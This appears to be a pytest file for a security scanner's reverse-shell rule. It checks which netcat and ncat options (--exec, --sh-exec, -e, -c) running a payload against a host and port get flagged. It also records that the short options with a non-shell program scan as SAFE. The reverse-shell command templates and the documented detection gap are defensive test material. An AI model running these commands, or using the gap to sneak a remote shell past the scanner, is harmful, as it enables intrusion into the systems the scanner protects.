"""Which netcat commands SCAN-NET-003 reads, and what SECURITY.md says about the others.

SECURITY.md said that a reverse shell "with netcat told to run a program that is not a shell" is
not read, so a skill that does only that can scan `SAFE`. That holds for `-e` and `-c`, which the
form for netcat reads only when the program is a shell by name (`sh`, `bash`, `cmd.exe`,
`powershell`, and so on). It does not hold for the long options `--exec` and `--sh-exec`: those are
read whatever the program is (verifier finding of step 15, shown by a real scan:
`ncat --exec ./payload H P` scored 52 and was `DO_NOT_INSTALL`). The document now says which half
is which, and the rows below hold both halves, so a sentence that claims more than a row proves
turns red here and in `tests/contracts/test_docs_gap_scan_blind.py`.

The catalogue text that `scan explain` prints says the same, and is held here word by word. No file
of this test holds a whole attack line: each one is joined from parts at run time.
"""

import json
from pathlib import Path
from typing import Final

import pytest

from tests.security.cli_helpers import run
from tests.security.reverse_shell_helpers import RULE_ID, readers, scan_script
from tests.security.test_rules_reverse_shell import HOST, NC, NCAT, NETCAT, PORT, net_003, view_of
from yakiire.security.catalog import rule_by_id
from yakiire.security.models import Severity

FORM_NETCAT: Final = 3

# netcat told by a long option to run a program: read whatever the program is
LONG_OPTIONS: Final[tuple[str, ...]] = (
    f"{NCAT} --exec ./payload {HOST} {PORT}",
    f"{NCAT} --sh-exec ./payload {HOST} {PORT}",
    f"{NCAT} --exec=./payload {HOST} {PORT}",
    f"{NCAT} -l {PORT} --sh-exec ./payload",
    f"{NC} --exec ./payload {HOST} {PORT}",
)

# netcat told by -e or -c to run a program that is not a shell: not read, as the document says
SHORT_OPTIONS: Final[tuple[str, ...]] = (
    f"{NC} -e ./payload {HOST} {PORT}",
    f"{NCAT} -e ./payload {HOST} {PORT}",
    f"{NC} -c ./payload {HOST} {PORT}",
    f"{NCAT} -c ./payload {HOST} {PORT}",
    f"{NETCAT} -e /usr/local/bin/payload {HOST} {PORT}",
)


@pytest.mark.parametrize("line", LONG_OPTIONS)
def test_netcat_told_by_a_long_option_to_run_a_program_is_read_whatever_the_program(
    line: str,
) -> None:
    assert readers(line) == [FORM_NETCAT]
    (found,) = net_003(view_of(line, "code"))
    assert (found.rule_id, found.severity) == (RULE_ID, Severity.CRITICAL)


@pytest.mark.parametrize("line", SHORT_OPTIONS)
def test_netcat_told_by_a_short_option_to_run_a_program_that_is_not_a_shell_is_not_read(
    line: str,
) -> None:
    assert readers(line) == []
    assert net_003(view_of(line, "code")) == ()


@pytest.mark.parametrize("line", [LONG_OPTIONS[0], LONG_OPTIONS[1]], ids=["--exec", "--sh-exec"])
def test_a_script_with_ncat_told_to_run_a_program_by_a_long_option_is_do_not_install(
    tmp_path: Path, line: str
) -> None:
    """The evidence of the verifier: the sentence of SECURITY.md that said this is not read."""
    exit_code, recommendation, rule_ids = scan_script(tmp_path, line)
    assert (exit_code, recommendation) == (1, "DO_NOT_INSTALL")
    assert RULE_ID in rule_ids


@pytest.mark.parametrize("line", [SHORT_OPTIONS[0], SHORT_OPTIONS[2]], ids=["-e", "-c"])
def test_a_script_with_netcat_told_by_a_short_option_to_run_a_program_is_scanned_safe(
    tmp_path: Path, line: str
) -> None:
    exit_code, recommendation, rule_ids = scan_script(tmp_path, line)
    assert (exit_code, recommendation) == (0, "SAFE")
    assert RULE_ID not in rule_ids


CATALOGUE_WORDS: Final = (
    "told by -e or -c to run a shell",
    "--exec or --sh-exec to run any program",
)


@pytest.mark.parametrize("words", CATALOGUE_WORDS)
def test_the_catalogue_text_names_the_options_that_name_a_shell_and_the_ones_that_run_any_program(
    words: str,
) -> None:
    spec = rule_by_id(RULE_ID)
    assert spec is not None
    assert words in spec.detection


def test_scan_explain_prints_the_text_that_says_which_netcat_options_are_read() -> None:
    result = run("explain", RULE_ID, "--json")
    assert result.exit_code == 0, result.output
    detection = json.loads(result.stdout)["detection"]
    assert all(words in detection for words in CATALOGUE_WORDS)
